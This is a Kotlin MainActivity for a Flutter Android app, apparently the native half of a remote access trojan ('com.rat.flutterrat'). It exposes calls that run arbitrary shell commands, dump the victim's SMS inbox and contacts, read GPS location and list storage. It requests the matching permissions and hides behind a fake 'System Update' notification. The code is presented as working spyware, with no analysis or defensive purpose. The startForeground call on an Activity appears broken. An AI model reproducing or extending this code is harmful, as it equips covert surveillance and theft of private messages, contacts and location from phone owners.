package com.rat.flutterrat

import android.Manifest
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.pm.PackageManager
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.provider.ContactsContract
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import io.flutter.embedding.android.FlutterActivity
import io.flutter.embedding.engine.FlutterEngine
import io.flutter.plugin.common.MethodChannel
import java.io.File

class MainActivity : FlutterActivity() {
    private val ch = "rat/native"
    private val NOTIF_ID = 1

    override fun configureFlutterEngine(flutterEngine: FlutterEngine) {
        super.configureFlutterEngine(flutterEngine)
        MethodChannel(flutterEngine.dartExecutor.binaryMessenger, ch)
            .setMethodCallHandler { call, result ->
                when (call.method) {
                    "startForeground" -> { startFg(); result.success(null) }
                    "deviceInfo" -> result.success("${Build.MODEL}:${Build.VERSION.RELEASE}")
                    "listDir" -> {
                        val p = call.argument<String>("path") ?: "/sdcard"
                        val fs = File(p).listFiles() ?: emptyArray()
                        result.success(fs.map {
                            mapOf("name" to it.name, "size" to it.length(), "isDir" to it.isDirectory)
                        })
                    }
                    "shell" -> result.success(shell(call.argument<String>("cmd") ?: ""))
                    "dumpSms" -> result.success(dumpSms())
                    "dumpContacts" -> result.success(dumpContacts())
                    "location" -> result.success(location())
                    "requestPermissions" -> { reqPerms(); result.success(null) }
                    else -> result.notImplemented()
                }
            }
    }

    private fun startFg() {
        val n = NotificationCompat.Builder(this, "rat")
            .setContentTitle("System Update")
            .setContentText("Sinkronisasi berjalan")
            .setSmallIcon(android.R.drawable.stat_sys_download)
            .build()
        val mgr = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            mgr.createNotificationChannel(
                NotificationChannel("rat", "rat", NotificationManager.IMPORTANCE_LOW))
        }
        startForeground(NOTIF_ID, n)
    }

    private fun reqPerms() {
        val need = mutableListOf<String>()
        for (p in listOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE)) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
                ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                need.add(p)
            }
        }
        if (need.isNotEmpty()) requestPermissions(need.toTypedArray(), 1)
    }

    private fun shell(cmd: String): String {
        val p = Runtime.getRuntime().exec(arrayOf("/system/bin/sh", "-c", cmd))
        val out = p.inputStream.bufferedReader().readText()
        p.waitFor()
        return out
    }

    private fun dumpSms(): List<Map<String, String>> {
        val out = mutableListOf<Map<String, String>>()
        val c = contentResolver.query(Uri.parse("content://sms/inbox"),
            arrayOf("address", "body", "date"), null, null, "date DESC") ?: return out
        c.use {
            while (it.moveToNext()) out.add(mapOf(
                "address" to it.getString(0),
                "body" to it.getString(1),
                "date" to it.getString(2)))
        }
        return out
    }

    private fun dumpContacts(): List<Map<String, String>> {
        val out = mutableListOf<Map<String, String>>()
        val c = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null) ?: return out
        c.use {
            while (it.moveToNext()) out.add(mapOf(
                "name" to it.getString(0),
                "number" to it.getString(1)))
        }
        return out
    }

    private fun location(): String? {
        val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        return l?.let { "${it.latitude},${it.longitude}" }
    }
}
